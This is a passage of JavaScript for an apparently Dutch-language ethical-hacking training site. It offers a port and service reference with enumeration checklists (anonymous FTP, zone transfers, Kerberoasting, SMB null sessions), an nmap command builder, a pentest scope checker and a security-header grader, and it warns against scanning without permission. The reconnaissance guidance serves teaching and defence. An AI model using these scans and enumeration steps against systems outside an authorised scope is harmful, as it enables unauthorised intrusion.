/* ======================================================================
   NineMinds Cyber Dojo — gereedschap voor de ethical hacker
   Acht labs voor Hacker HQ en het leerpad Ethical hacker. Alles draait in de
   browser: er gaat niets het netwerk op en er wordt niets uitgevoerd. Ze
   helpen denken en plannen (scope, scan, enumeratie, rapport), ze vallen
   niets aan. Zie docs/adr/0005-hacker-hq.md.
   ====================================================================== */
(function () {
  'use strict';
  const CS = window.CS;
  const { el, esc } = CS.util;

  function shell(title, bodyNode) {
    const box = el('div', { class: 'lab' });
    box.append(el('div', { class: 'lab-head' }, el('span', { class: 'title', html: title })), el('div', { class: 'lab-body' }, bodyNode));
    return box;
  }
  function copyText(txt, btn) {
    const done = () => { if (btn) { const old = btn.textContent; btn.textContent = 'Gekopieerd'; setTimeout(() => { btn.textContent = old; }, 1200); } };
    if (navigator.clipboard && window.isSecureContext) navigator.clipboard.writeText(txt).then(done, () => fallback());
    else fallback();
    function fallback() { const t = el('textarea', { style: 'position:fixed;left:-9999px' }); t.value = txt; document.body.append(t); t.select(); try { document.execCommand('copy'); done(); } catch (e) { /* niets */ } t.remove(); }
  }
  CS.copyText = copyText;
  const verdict = (ok, text) => el('span', { class: 'hq-verdict ' + (ok === true ? 'ok' : ok === false ? 'no' : 'mid') }, [CS.icon(ok === true ? 'check' : ok === false ? 'cross' : 'chevron', 15), el('span', { text })]);

  // =====================================================================
  //  Poort- en dienstenreferentie
  // =====================================================================
  const PORTS = [
    { p: '21', proto: 'tcp', svc: 'FTP', what: 'Bestandsoverdracht, vaak oud en onversleuteld.', enum: ['Banner en versie lezen (nmap -sV)', 'Anonieme login proberen (gebruiker anonymous)', 'Schrijfrechten in een map die ook via de webserver bereikbaar is?'], mis: ['Anonymous aan met gevoelige bestanden', 'Wachtwoorden in platte tekst over het netwerk', 'Oude, kwetsbare versies (bijv. vsftpd 2.3.4)'], def: 'Uitzetten of vervangen door SFTP; anonymous uit; alleen bereikbaar waar nodig.' },
    { p: '22', proto: 'tcp', svc: 'SSH', what: 'Beheer op afstand van Linux en netwerkapparatuur.', enum: ['Versie en algoritmen (nmap -sV, ssh-audit)', 'Welke authenticatie mag: wachtwoord, sleutel?', 'Gevonden sleutels en hergebruikte wachtwoorden proberen (binnen scope)'], mis: ['Wachtwoordlogin voor root', 'Zwakke of hergebruikte wachtwoorden', 'Privésleutels zonder wachtwoord in back-ups'], def: 'Alleen sleutels, geen root-login, MFA of een bastion, fail2ban en logging.' },
    { p: '23', proto: 'tcp', svc: 'Telnet', what: 'Oud beheerprotocol zonder versleuteling.', enum: ['Banner lezen: welk apparaat?', 'Standaardwachtwoorden van de leverancier opzoeken'], mis: ['Standaardinloggegevens', 'Alles in platte tekst'], def: 'Uitzetten en vervangen door SSH.' },
    { p: '25', proto: 'tcp', svc: 'SMTP', what: 'Mail versturen tussen servers.', enum: ['Banner en ondersteunde commando\'s (EHLO)', 'Gebruikers raden met VRFY/EXPN/RCPT TO', 'Open relay controleren'], mis: ['Open relay', 'VRFY aan: gebruikersnamen lekken', 'Geen SPF/DKIM/DMARC voor het domein'], def: 'VRFY/EXPN uit, relay alleen voor geauthenticeerde gebruikers, SPF/DKIM/DMARC.' },
    { p: '53', proto: 'tcp/udp', svc: 'DNS', what: 'Namen naar adressen vertalen.', enum: ['Zone transfer proberen (dig axfr @server domein)', 'Subdomeinen zoeken (woordenlijst, certificaatlogboeken)', 'Recursie open voor iedereen?'], mis: ['AXFR toegestaan voor iedereen: hele netwerkkaart in één keer', 'Open resolver (misbruik voor DDoS)'], def: 'AXFR alleen naar secundaire servers, geen open recursie.' },
    { p: '80', proto: 'tcp', svc: 'HTTP', what: 'Webserver zonder versleuteling.', enum: ['Technologie herkennen (whatweb, headers, broncode)', 'robots.txt, sitemap.xml, /.git/, back-upbestanden', 'Mappen en bestanden zoeken (gobuster/ffuf)', 'Virtuele hosts (Host-header) zoeken'], mis: ['Beheerpanelen met standaardwachtwoord', 'Mappenoverzicht aan', 'Oude CMS-plugins', 'Inloggen zonder TLS'], def: 'Doorsturen naar HTTPS, security-headers, patchen, beheer afschermen.' },
    { p: '88', proto: 'tcp', svc: 'Kerberos', what: 'Aanmelden in Active Directory. Een open 88 wijst op een domeincontroller.', enum: ['Domeinnaam bepalen', 'Geldige gebruikersnamen vaststellen (alleen binnen scope)', 'Accounts zonder pre-authenticatie (AS-REP)', 'Accounts met een SPN (Kerberoasting)'], mis: ['Serviceaccounts met zwakke wachtwoorden en een SPN', 'Pre-authenticatie uit'], def: 'Lange willekeurige wachtwoorden of gMSA voor serviceaccounts, AES in plaats van RC4, monitoren op 4769/4768.' },
    { p: '110', proto: 'tcp', svc: 'POP3', what: 'Mail ophalen, oud protocol.', enum: ['Banner en versie', 'Inloggen met gevonden gegevens: wat staat er in de mailbox?'], mis: ['Platte tekst zonder TLS'], def: 'Alleen POP3S (995) of uitzetten.' },
    { p: '111', proto: 'tcp/udp', svc: 'RPCbind', what: 'Wijst de weg naar RPC-diensten, vaak samen met NFS.', enum: ['rpcinfo -p doel', 'Staat NFS (2049) erachter?'], mis: ['NFS-exports open voor iedereen'], def: 'Alleen bereikbaar in het beheernet.' },
    { p: '135', proto: 'tcp', svc: 'MS-RPC', what: 'Windows RPC-endpointmapper.', enum: ['Welke RPC-interfaces zijn er?', 'Samen met 139/445 een Windows-host'], mis: ['Bereikbaar vanaf internet'], def: 'Nooit aan internet; firewall per segment.' },
    { p: '139, 445', proto: 'tcp', svc: 'SMB', what: 'Windows-bestandsdeling, ook Samba op Linux.', enum: ['Shares opsommen (smbclient -L, netexec smb)', 'Null session of gastaccount?', 'SMB-signing aan of uit?', 'Versie en OS (nmap --script smb-os-discovery)'], mis: ['Shares leesbaar voor iedereen met scripts of wachtwoorden', 'SMBv1 aan', 'Signing uit: relay-aanvallen mogelijk'], def: 'SMBv1 uit, signing verplicht, minimale sharerechten, nooit aan internet.' },
    { p: '161', proto: 'udp', svc: 'SNMP', what: 'Beheer en monitoring van netwerkapparatuur.', enum: ['Community strings proberen (public/private)', 'snmpwalk: processen, gebruikers, interfaces', 'Versie: v1/v2c zijn onversleuteld'], mis: ['Standaard community "public"', 'Schrijfrechten met "private"'], def: 'SNMPv3 met authenticatie en versleuteling, of uitzetten.' },
    { p: '389, 636', proto: 'tcp', svc: 'LDAP(S)', what: 'De adresboekdienst van Active Directory.', enum: ['Anonieme bind toegestaan?', 'Naamgevingscontext en domein opvragen', 'Met een account: gebruikers, groepen, beschrijvingen'], mis: ['Wachtwoorden in het veld description', 'Anonieme bind aan'], def: 'Anonieme bind uit, LDAP-signing en channel binding afdwingen.' },
    { p: '443', proto: 'tcp', svc: 'HTTPS', what: 'Webserver met TLS.', enum: ['Certificaat lezen: welke namen (SAN) staan erin?', 'TLS-versies en ciphers (testssl.sh, sslscan)', 'Daarna alles van HTTP'], mis: ['Oude TLS-versies', 'Interne hostnamen in het certificaat', 'Verlopen of zelfondertekende certificaten'], def: 'Alleen TLS 1.2+, HSTS, certificaten automatisch vernieuwen.' },
    { p: '1433', proto: 'tcp', svc: 'MSSQL', what: 'Microsoft SQL Server.', enum: ['Versie en instantienaam', 'Inloggen met sa en een zwak wachtwoord (binnen scope)', 'Rechten van het account'], mis: ['Account sa met zwak wachtwoord', 'xp_cmdshell aan'], def: 'Niet aan internet, sterke wachtwoorden, minimale rechten.' },
    { p: '2049', proto: 'tcp', svc: 'NFS', what: 'Bestandsdeling op Unix.', enum: ['showmount -e doel', 'Opties van de export: no_root_squash?'], mis: ['Export voor iedereen (*)', 'no_root_squash: root op je client is root op de share'], def: 'Exports beperken tot hosts, root_squash aan.' },
    { p: '3306', proto: 'tcp', svc: 'MySQL/MariaDB', what: 'Database.', enum: ['Versie', 'Inloggen als root zonder wachtwoord?', 'Databases en tabellen opsommen met gevonden gegevens'], mis: ['Bereikbaar van buiten', 'root zonder wachtwoord'], def: 'Luisteren op localhost of een intern adres, sterke wachtwoorden.' },
    { p: '3389', proto: 'tcp', svc: 'RDP', what: 'Windows-bureaublad op afstand.', enum: ['Versie en NLA aan of uit', 'Hostnaam en domein uit het certificaat'], mis: ['Aan internet zonder VPN of MFA', 'Zwakke wachtwoorden, geen lockout'], def: 'Alleen achter VPN of een gateway met MFA, NLA aan.' },
    { p: '5432', proto: 'tcp', svc: 'PostgreSQL', what: 'Database.', enum: ['Versie', 'Standaardaccount postgres met zwak wachtwoord?'], mis: ['Bereikbaar van buiten', 'trust-authenticatie in pg_hba.conf'], def: 'pg_hba.conf strak, alleen interne adressen.' },
    { p: '5985, 5986', proto: 'tcp', svc: 'WinRM', what: 'PowerShell op afstand (HTTP en HTTPS).', enum: ['Open poort betekent: wie geldige gegevens heeft en lid is van de juiste groep, krijgt een shell'], mis: ['Beheeraccounts met hergebruikte wachtwoorden'], def: 'Alleen vanaf beheerwerkplekken, logging van PowerShell aan.' },
    { p: '6379', proto: 'tcp', svc: 'Redis', what: 'In-memory database.', enum: ['Kun je zonder wachtwoord INFO opvragen?', 'Versie en configuratie'], mis: ['Geen authenticatie en bereikbaar van buiten'], def: 'requirepass of ACL\'s, alleen localhost, protected-mode aan.' },
    { p: '8080, 8443', proto: 'tcp', svc: 'Web (alternatief)', what: 'Vaak beheerinterfaces, proxies of applicatieservers (Tomcat, Jenkins).', enum: ['Wat draait er: titel, headers, foutpagina', 'Beheerpaneel met standaardwachtwoord?'], mis: ['Tomcat-manager of Jenkins open met standaardgegevens'], def: 'Beheerinterfaces niet aan internet, standaardwachtwoorden wijzigen.' },
    { p: '9200', proto: 'tcp', svc: 'Elasticsearch', what: 'Zoek- en logdatabase.', enum: ['GET / en /_cat/indices: zonder login leesbaar?'], mis: ['Open voor iedereen: datalekken'], def: 'Security-functies aan, niet aan internet.' },
    { p: '27017', proto: 'tcp', svc: 'MongoDB', what: 'Documentdatabase.', enum: ['Zonder authenticatie databases opsommen?'], mis: ['Open voor iedereen: bekend van grote datalekken'], def: 'Authenticatie aan, bind aan intern adres.' },
  ];
  CS.hackerData = CS.hackerData || {};
  CS.hackerData.ports = PORTS;

  CS.registerLab('portref', function (container, cfg) {
    const wrap = el('div', { class: 'lab-pad' });
    const q = el('input', { type: 'text', placeholder: 'Zoek op poort of dienst, bijv. 445 of smb', 'aria-label': 'Zoek een poort of dienst' });
    const list = el('div', { class: 'hq-portlist', role: 'list' });
    const detail = el('div', { class: 'hq-portdetail' });
    let cur = null;
    function show(e) {
      cur = e; detail.innerHTML = '';
      detail.append(
        el('div', { class: 'hq-porthead' }, [el('span', { class: 'num', text: e.p + '/' + e.proto }), el('strong', { text: e.svc })]),
        el('p', { text: e.what }),
        el('h4', { text: 'Wat je enumereert' }), el('ul', {}, e.enum.map((x) => el('li', { text: x }))),
        el('h4', { text: 'Wat vaak misgaat' }), el('ul', {}, e.mis.map((x) => el('li', { text: x }))),
        el('h4', { text: 'Wat de beheerder doet' }), el('p', { text: e.def }),
      );
      draw();
    }
    function draw() {
      const t = q.value.trim().toLowerCase();
      list.innerHTML = '';
      PORTS.filter((e) => !t || e.p.split(/,\s*/).some((p) => p.startsWith(t)) || e.svc.toLowerCase().includes(t) || e.what.toLowerCase().includes(t))
        .forEach((e) => list.append(el('button', { class: 'hq-portrow' + (cur === e ? ' on' : ''), role: 'listitem', onclick: () => show(e) }, [el('span', { class: 'num', text: e.p }), el('span', { text: e.svc })])));
      if (!list.children.length) list.append(el('p', { class: 'found-note', text: 'Niets gevonden. Probeer een poortnummer of een dienst.' }));
    }
    q.addEventListener('input', draw);
    const start = cfg.focus ? PORTS.find((e) => e.p.split(/,\s*/).includes(String(cfg.focus))) : PORTS.find((e) => e.p === '139, 445');
    wrap.append(q, el('div', { class: 'hq-split' }, [list, detail]));
    show(start || PORTS[0]);
    container.append(shell('<b>Poort- en dienstenreferentie</b> — van open poort naar de juiste vraag', wrap));
  });

  // =====================================================================
  //  Nmap-commandobouwer
  // =====================================================================
  CS.registerLab('nmapbuilder', function (container, cfg) {
    const S = { target: cfg.target || '10.10.20.5', type: '-sS', ports: 'top1000', custom: '22,80,443', sV: true, sC: false, O: false, Pn: false, T: 'T3', open: true, out: true, udpTop: false };
    const TYPES = [
      ['-sS', 'SYN-scan', 'Half-open: stuurt SYN, krijgt SYN-ACK (open) of RST (dicht) en rondt de handdruk niet af. Snel en de standaard als je root bent.', 2],
      ['-sT', 'Connect-scan', 'Maakt een volledige TCP-verbinding. Werkt zonder root, maar komt in de logs van de applicatie terecht.', 3],
      ['-sU', 'UDP-scan', 'UDP-poorten (DNS, SNMP, TFTP). Traag, want een dichte poort antwoordt vaak niet. Begin met --top-ports 20.', 2],
      ['-sn', 'Host discovery', 'Alleen kijken welke hosts aan staan (ping-sweep), geen poortscan. De eerste stap op een onbekend netwerk.', 1],
    ];
    const PORTSETS = [['top1000', 'Top 1000 (standaard)', '', 2], ['top100', 'Top 100 (-F)', '-F', 1], ['all', 'Alle 65535 (-p-)', '-p-', 4], ['custom', 'Eigen lijst (-p)', '', 2]];
    const TIMING = [['T0', 'Paranoid'], ['T1', 'Sneaky'], ['T2', 'Polite'], ['T3', 'Normal'], ['T4', 'Aggressive'], ['T5', 'Insane']];
    const wrap = el('div', { class: 'lab-pad' });
    const tgt = el('input', { type: 'text', value: S.target, 'aria-label': 'Doel', spellcheck: 'false' });
    tgt.addEventListener('input', () => { S.target = tgt.value.trim(); refresh(); });
    const cmd = el('div', { class: 'sqlquery hq-cmd' });
    const copyBtn = el('button', { class: 'btn small', text: 'Kopieer', onclick: () => copyText(cmd.textContent, copyBtn) });
    const expl = el('ul', { class: 'hq-flaglist' });
    const noise = el('div', { class: 'hq-noise' });
    function chipRow(label, items, get, set) {
      const row = el('div', {}, [el('label', { text: label })]);
      const chips = el('div', { class: 'chip-row', style: 'margin:0' });
      items.forEach((it) => chips.append(el('button', { class: 'chip', 'data-v': it[0], text: it[1], 'aria-pressed': 'false', onclick: () => { set(it[0]); refresh(); } })));
      row.append(chips); row.__sync = () => chips.querySelectorAll('.chip').forEach((c) => { const on = get() === c.getAttribute('data-v'); c.classList.toggle('on', on); c.setAttribute('aria-pressed', String(on)); });
      return row;
    }
    function toggle(label, key) {
      const b = el('button', { class: 'chip', text: label, 'aria-pressed': 'false', onclick: () => { S[key] = !S[key]; refresh(); } });
      b.__sync = () => { b.classList.toggle('on', !!S[key]); b.setAttribute('aria-pressed', String(!!S[key])); };
      return b;
    }
    const rows = [
      chipRow('Soort scan', TYPES, () => S.type, (v) => { S.type = v; }),
      chipRow('Poorten', PORTSETS, () => S.ports, (v) => { S.ports = v; }),
      chipRow('Tempo (-T)', TIMING.map((t) => [t[0], t[0] + ' ' + t[1]]), () => S.T, (v) => { S.T = v; }),
    ];
    const custom = el('input', { type: 'text', value: S.custom, 'aria-label': 'Eigen poortlijst', spellcheck: 'false' });
    custom.addEventListener('input', () => { S.custom = custom.value.replace(/\s/g, ''); refresh(); });
    const toggles = [toggle('-sV versies', 'sV'), toggle('-sC standaardscripts', 'sC'), toggle('-O besturingssysteem', 'O'), toggle('-Pn geen ping', 'Pn'), toggle('--open alleen open', 'open'), toggle('-oA uitvoer bewaren', 'out')];
    function refresh() {
      rows.forEach((r) => r.__sync()); toggles.forEach((t) => t.__sync());
      custom.style.display = S.ports === 'custom' && S.type !== '-sn' ? '' : 'none';
      const parts = ['nmap'], ex = [];
      let n = 0;
      const t = TYPES.find((x) => x[0] === S.type);
      parts.push(S.type); ex.push([S.type, t[2]]); n += t[3];
      if (S.type !== '-sn') {
        const ps = PORTSETS.find((x) => x[0] === S.ports);
        if (S.ports === 'custom') { parts.push('-p ' + (S.custom || '80')); ex.push(['-p ' + (S.custom || '80'), 'Alleen deze poorten. Gericht en stil: handig als je al weet wat je zoekt.']); }
        else if (ps[2]) { parts.push(ps[2]); ex.push([ps[2], S.ports === 'all' ? 'Alle 65535 TCP-poorten. Diensten op een rare poort mis je anders; doe dit op elk doel, maar reken op tijd en lawaai.' : 'Alleen de 100 meest gebruikte poorten. Een snelle eerste blik.']); }
        else ex.push(['(geen -p)', 'Zonder poortoptie scant nmap de 1000 meest voorkomende TCP-poorten.']);
        n += ps[3];
        if (S.sV) { parts.push('-sV'); ex.push(['-sV', 'Versiedetectie: praat met de dienst om naam en versie te achterhalen. Daarmee zoek je bekende kwetsbaarheden op.']); n += 1; }
        if (S.sC) { parts.push('-sC'); ex.push(['-sC', 'Draait de NSE-scripts uit de categorie default: banners, titels, anonieme toegang. Veilig bedoeld, maar wel actief.']); n += 1; }
        if (S.O) { parts.push('-O'); ex.push(['-O', 'Raadt het besturingssysteem uit de manier waarop de TCP/IP-stack antwoordt. Vraagt root.']); n += 1; }
        if (S.open) { parts.push('--open'); ex.push(['--open', 'Toont alleen open poorten; scheelt ruis in je uitvoer, niet op het netwerk.']); }
      }
      if (S.Pn) { parts.push('-Pn'); ex.push(['-Pn', 'Slaat de ping-check over en behandelt elke host als "aan". Nodig als ICMP geblokkeerd is, maar maakt een scan op een hele reeks veel trager.']); n += 1; }
      parts.push('-' + S.T); ex.push(['-' + S.T, { T0: 'Eén probe per vijf minuten: om een IDS te ontwijken. Onpraktisch traag.', T1: 'Zeer traag, vijftien seconden tussen probes.', T2: 'Rustig, spaart bandbreedte en kwetsbare apparaten (OT!).', T3: 'De standaard.', T4: 'Sneller; prima op een stabiel lab- of LAN-netwerk. Gangbaar in CTF\'s.', T5: 'Zo snel dat je resultaten mist en apparaten kunt verstoren.' }[S.T]]);
      n += { T0: -2, T1: -2, T2: -1, T3: 0, T4: 1, T5: 2 }[S.T];
      if (S.out) { parts.push('-oA scan_' + (S.target.replace(/[^0-9a-z.]/gi, '_').replace(/_+$/, '') || 'doel')); ex.push(['-oA', 'Bewaart de uitvoer in drie formaten (normaal, grepbaar, XML). Je bewijs voor het rapport, en invoer voor andere tools.']); }
      parts.push(S.target || '<doel>');
      cmd.textContent = parts.join(' ');
      expl.innerHTML = '';
      ex.forEach(([f, d]) => expl.append(el('li', {}, [el('code', { text: f }), el('span', { text: d })])));
      const lvl = Math.max(0, Math.min(6, n));
      noise.innerHTML = '';
      noise.append(el('span', { class: 'stamp', text: 'Lawaai' }), el('span', { class: 'hq-pips', 'aria-hidden': 'true' }, [0, 1, 2, 3, 4, 5].map((i) => el('i', { class: i < lvl ? 'on' : '' }))),
        el('span', { text: ['Fluisterstil', 'Stil', 'Rustig', 'Merkbaar', 'Luid', 'Zeer luid', 'Alarmbellen'][lvl] + (/\/\d+$/.test(S.target) ? ' · een hele reeks: vermenigvuldig met het aantal hosts' : '') }));
    }
    wrap.append(el('label', { text: 'Doel (IP, reeks of hostnaam, alleen binnen je scope)' }), tgt, ...rows, custom, el('label', { text: 'Opties' }), el('div', { class: 'chip-row', style: 'margin:0' }, toggles),
      el('div', { class: 'hq-cmdrow' }, [cmd, copyBtn]), noise, expl,
      el('div', { class: 'callout warn' }, [el('p', { text: 'Scan alleen systemen waarvoor je schriftelijke toestemming hebt, of je eigen lab. Een poortscan op andermans systeem kan al strafbaar zijn of een opdracht kosten.' })]));
    refresh();
    container.append(shell('<b>Nmap-commandobouwer</b> — weet wat elke vlag doet voordat je op Enter drukt', wrap));
  });

  // =====================================================================
  //  Scope-checker (IPv4, CIDR, reeksen, hostnamen, wildcards, uitsluitingen)
  // =====================================================================
  const ip2n = (s) => { const m = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/.exec(s); if (!m) return null; const o = m.slice(1).map(Number); if (o.some((x) => x > 255)) return null; return ((o[0] << 24) >>> 0) + (o[1] << 16) + (o[2] << 8) + o[3]; };
  const n2ip = (n) => [n >>> 24, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join('.');
  function parseRule(raw) {
    let s = raw.trim(); if (!s || s.startsWith('#')) return null;
    const neg = s.startsWith('!'); if (neg) s = s.slice(1).trim();
    let m;
    if ((m = /^(\d+\.\d+\.\d+\.\d+)\/(\d{1,2})$/.exec(s))) {
      const base = ip2n(m[1]), bits = +m[2]; if (base == null || bits > 32) return { raw, bad: true };
      const mask = bits === 0 ? 0 : (0xffffffff << (32 - bits)) >>> 0; const lo = (base & mask) >>> 0, hi = (lo | (~mask >>> 0)) >>> 0;
      return { raw, neg, kind: 'net', lo, hi, label: n2ip(lo) + '/' + bits, count: hi - lo + 1 };
    }
    if ((m = /^(\d+\.\d+\.\d+\.\d+)\s*-\s*(\d+(?:\.\d+\.\d+\.\d+)?)$/.exec(s))) {
      const lo = ip2n(m[1]); let hi = m[2].includes('.') ? ip2n(m[2]) : ip2n(m[1].replace(/\d+$/, m[2]));
      if (lo == null || hi == null || hi < lo) return { raw, bad: true };
      return { raw, neg, kind: 'net', lo, hi, label: n2ip(lo) + ' – ' + n2ip(hi), count: hi - lo + 1 };
    }
    if (ip2n(s) != null) { const n = ip2n(s); return { raw, neg, kind: 'net', lo: n, hi: n, label: s, count: 1 }; }
    if (/^(\*\.)?[a-z0-9-]+(\.[a-z0-9-]+)+\.?$/i.test(s)) return { raw, neg, kind: 'host', wild: s.startsWith('*.'), name: s.replace(/^\*\./, '').replace(/\.$/, '').toLowerCase(), label: s.toLowerCase() };
    return { raw, bad: true };
  }
  function ruleHits(r, t) {
    const n = ip2n(t);
    if (r.kind === 'net') return n != null && n >= r.lo && n <= r.hi;
    if (n != null) return false;
    const h = t.toLowerCase().replace(/\.$/, '');
    return r.wild ? h.endsWith('.' + r.name) : h === r.name;
  }
  function checkScope(rules, target) {
    const t = target.trim().replace(/^https?:\/\//i, '').replace(/[/:].*$/, '');
    const ex = rules.find((r) => r.neg && ruleHits(r, t));
    if (ex) return { t, ok: false, why: 'Uitgesloten door ' + ex.raw.trim() };
    const inc = rules.find((r) => !r.neg && ruleHits(r, t));
    if (inc) return { t, ok: true, why: 'Binnen ' + inc.label };
    const wildParent = rules.find((r) => !r.neg && r.kind === 'host' && !r.wild && t.toLowerCase().endsWith('.' + r.name));
    return { t, ok: false, why: wildParent ? 'Een subdomein van ' + wildParent.name + ', maar alleen die exacte naam staat in scope (geen *.)' : 'Staat niet in de scope. Niet testen; vraag het na bij de opdrachtgever.' };
  }
  CS.hackerData.checkScope = (scopeLines, target) => checkScope(scopeLines.map(parseRule).filter((r) => r && !r.bad), target);

  CS.registerLab('scope', function (container, cfg) {
    const wrap = el('div', { class: 'lab-pad' });
    const sc = el('textarea', { rows: '6', spellcheck: 'false', 'aria-label': 'Scope-regels' }); sc.value = (cfg.scope || ['10.10.20.0/24', '!10.10.20.1']).join('\n');
    const ts = el('textarea', { rows: '6', spellcheck: 'false', 'aria-label': 'Te controleren doelen' }); ts.value = (cfg.test || ['10.10.20.7']).join('\n');
    const rulesOut = el('div', {}); const out = el('div', {});
    function run() {
      const rules = sc.value.split('\n').map(parseRule).filter(Boolean);
      rulesOut.innerHTML = '';
      const tb = el('tbody');
      rules.forEach((r) => tb.append(el('tr', {}, [el('td', { class: 'num', text: r.raw.trim() }), el('td', { text: r.bad ? 'Niet te lezen' : r.neg ? 'Uitsluiting' : r.kind === 'host' ? (r.wild ? 'Domein met alle subdomeinen' : 'Precies deze hostnaam') : 'Adressen' }), el('td', { class: 'num', text: r.bad ? '—' : r.kind === 'net' ? r.label + (r.count > 1 ? ' · ' + r.count.toLocaleString('nl-NL') + ' adressen' : '') : r.label })])));
      rulesOut.append(el('table', { class: 'hq-table' }, [el('thead', {}, el('tr', {}, [el('th', { text: 'Regel' }), el('th', { text: 'Betekenis' }), el('th', { text: 'Bereik' })])), tb]));
      out.innerHTML = '';
      const good = rules.filter((r) => !r.bad);
      const tb2 = el('tbody');
      ts.value.split('\n').map((x) => x.trim()).filter(Boolean).forEach((t) => { const r = checkScope(good, t); tb2.append(el('tr', {}, [el('td', { class: 'num', text: r.t }), el('td', {}, verdict(r.ok, r.ok ? 'In scope' : 'Buiten scope')), el('td', { text: r.why })])); });
      out.append(el('table', { class: 'hq-table' }, [el('thead', {}, el('tr', {}, [el('th', { text: 'Doel' }), el('th', { text: 'Oordeel' }), el('th', { text: 'Waarom' })])), tb2]));
    }
    sc.addEventListener('input', run); ts.addEventListener('input', run);
    wrap.append(el('div', { class: 'lab-grid2' }, [el('div', {}, [el('label', { text: 'Scope uit de opdracht (één per regel; ! = uitsluiting, *.domein = alle subdomeinen)' }), sc]), el('div', {}, [el('label', { text: 'Wat wil je testen?' }), ts])]),
      el('h4', { text: 'Zo leest de checker je scope' }), rulesOut, el('h4', { text: 'Oordeel' }), out);
    run();
    container.append(shell('<b>Scope-checker</b> — eerst kijken of het mag, dan pas testen', wrap));
  });

  // =====================================================================
  //  Security-header-check
  // =====================================================================
  const DEMO_HEADERS = 'HTTP/1.1 200 OK\nDate: Thu, 17 Dec 2026 09:12:44 GMT\nServer: Apache/2.4.29 (Ubuntu)\nX-Powered-By: PHP/7.2.24\nContent-Type: text/html; charset=UTF-8\nSet-Cookie: PHPSESSID=9f2c1e7ab3; path=/\nSet-Cookie: lang=nl; path=/; Secure\nX-Frame-Options: SAMEORIGIN\nAccess-Control-Allow-Origin: *';
  function analyseHeaders(text) {
    const lines = text.split(/\r?\n/).map((l) => l.trim()).filter(Boolean);
    const H = {}; const cookies = [];
    lines.forEach((l) => { const i = l.indexOf(':'); if (i < 1 || /^HTTP\//i.test(l)) return; const k = l.slice(0, i).trim().toLowerCase(), v = l.slice(i + 1).trim(); if (k === 'set-cookie') cookies.push(v); else H[k] = H[k] ? H[k] + ', ' + v : v; });
    const res = []; let score = 100;
    const add = (ok, name, text, cost) => { res.push({ ok, name, text }); if (ok === false) score -= cost; else if (ok === null) score -= Math.round(cost / 2); };
    const hsts = H['strict-transport-security'];
    if (!hsts) add(false, 'Strict-Transport-Security', 'Ontbreekt. Een browser mag de site dan ook via HTTP proberen; een aanvaller op hetzelfde netwerk kan downgraden. Advies: max-age=31536000; includeSubDomains.', 20);
    else { const ma = +((/max-age=(\d+)/i.exec(hsts) || [])[1] || 0); add(ma >= 15552000 ? true : null, 'Strict-Transport-Security', ma >= 15552000 ? 'Aanwezig met max-age ' + ma + ' (minstens een half jaar).' : 'Aanwezig, maar max-age ' + ma + ' is kort. Kies minstens 15552000 (180 dagen).', 10); }
    const csp = H['content-security-policy'];
    if (!csp) add(false, 'Content-Security-Policy', 'Ontbreekt. CSP is de tweede verdedigingslinie tegen XSS: zonder CSP voert de browser elk ingevoegd script uit.', 20);
    else { const weak = /'unsafe-inline'|'unsafe-eval'|\*\s|\*;|\*$/.test(csp) && !/'nonce-|'strict-dynamic'/.test(csp); add(weak ? null : true, 'Content-Security-Policy', weak ? 'Aanwezig, maar met unsafe-inline, unsafe-eval of een wildcard. Dan houdt hij XSS nauwelijks tegen. Werk met nonces of hashes.' : 'Aanwezig zonder de bekende zwakke plekken.', 14); }
    add(/nosniff/i.test(H['x-content-type-options'] || '') ? true : false, 'X-Content-Type-Options', H['x-content-type-options'] ? 'Staat op ' + H['x-content-type-options'] + '.' : 'Ontbreekt. Zonder nosniff kan een browser een geüpload bestand als script of HTML gaan uitvoeren.', 8);
    const fa = csp && /frame-ancestors/i.test(csp);
    add(H['x-frame-options'] || fa ? true : false, 'Clickjacking (X-Frame-Options of frame-ancestors)', H['x-frame-options'] || fa ? 'Beschermd' + (fa ? ' via CSP frame-ancestors.' : ' via X-Frame-Options: ' + H['x-frame-options'] + '.') : 'Ontbreekt. Een andere site kan deze pagina onzichtbaar in een iframe laden en je laten klikken (clickjacking).', 10);
    add(H['referrer-policy'] ? true : null, 'Referrer-Policy', H['referrer-policy'] ? 'Staat op ' + H['referrer-policy'] + '.' : 'Ontbreekt. De volledige URL, met eventuele tokens erin, kan naar andere sites lekken. Advies: strict-origin-when-cross-origin.', 6);
    add(H['permissions-policy'] ? true : null, 'Permissions-Policy', H['permissions-policy'] ? 'Aanwezig.' : 'Ontbreekt. Leg vast dat de site geen camera, microfoon of locatie nodig heeft.', 4);
    const leak = [H.server, H['x-powered-by'], H['x-aspnet-version']].filter((v) => v && /\d/.test(v));
    add(leak.length ? false : true, 'Versie-informatie', leak.length ? 'Lekt versies: ' + leak.join(' · ') + '. Een aanvaller zoekt daarmee direct bekende kwetsbaarheden op. Haal versienummers uit Server en X-Powered-By (en patch).' : 'Geen versienummers in Server of X-Powered-By.', 8);
    const acao = H['access-control-allow-origin'];
    if (acao) add(acao === '*' ? (/true/i.test(H['access-control-allow-credentials'] || '') ? false : null) : true, 'CORS', acao === '*' ? 'Access-Control-Allow-Origin: * — elke site mag antwoorden lezen. Prima voor publieke data, fout voor een API met gebruikersgegevens.' : 'Beperkt tot ' + acao + '.', 8);
    cookies.forEach((c) => {
      const name = c.split('=')[0]; const miss = [];
      if (!/;\s*secure/i.test(c)) miss.push('Secure'); if (!/;\s*httponly/i.test(c)) miss.push('HttpOnly'); if (!/;\s*samesite=/i.test(c)) miss.push('SameSite');
      const session = /sess|sid|token|auth|jwt/i.test(name);
      add(miss.length ? (session ? false : null) : true, 'Cookie ' + name, miss.length ? 'Mist ' + miss.join(', ') + '.' + (session ? ' Dit lijkt een sessiecookie: zonder HttpOnly kan XSS hem stelen, zonder Secure gaat hij over HTTP, zonder SameSite helpt dat bij CSRF.' : '') : 'Secure, HttpOnly en SameSite gezet.', session ? 10 : 4);
    });
    score = Math.max(0, score);
    const grade = score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 60 ? 'C' : score >= 45 ? 'D' : score >= 30 ? 'E' : 'F';
    return { res, score, grade };
  }
  CS.hackerData.analyseHeaders = analyseHeaders;
  CS.registerLab('headers', function (container, cfg) {
    const wrap = el('div', { class: 'lab-pad' });
    const ta = el('textarea', { rows: '9', spellcheck: 'false', 'aria-label': 'HTTP-antwoordheaders' }); ta.value = cfg.headers || DEMO_HEADERS;
    const out = el('div', {});
    function run() {
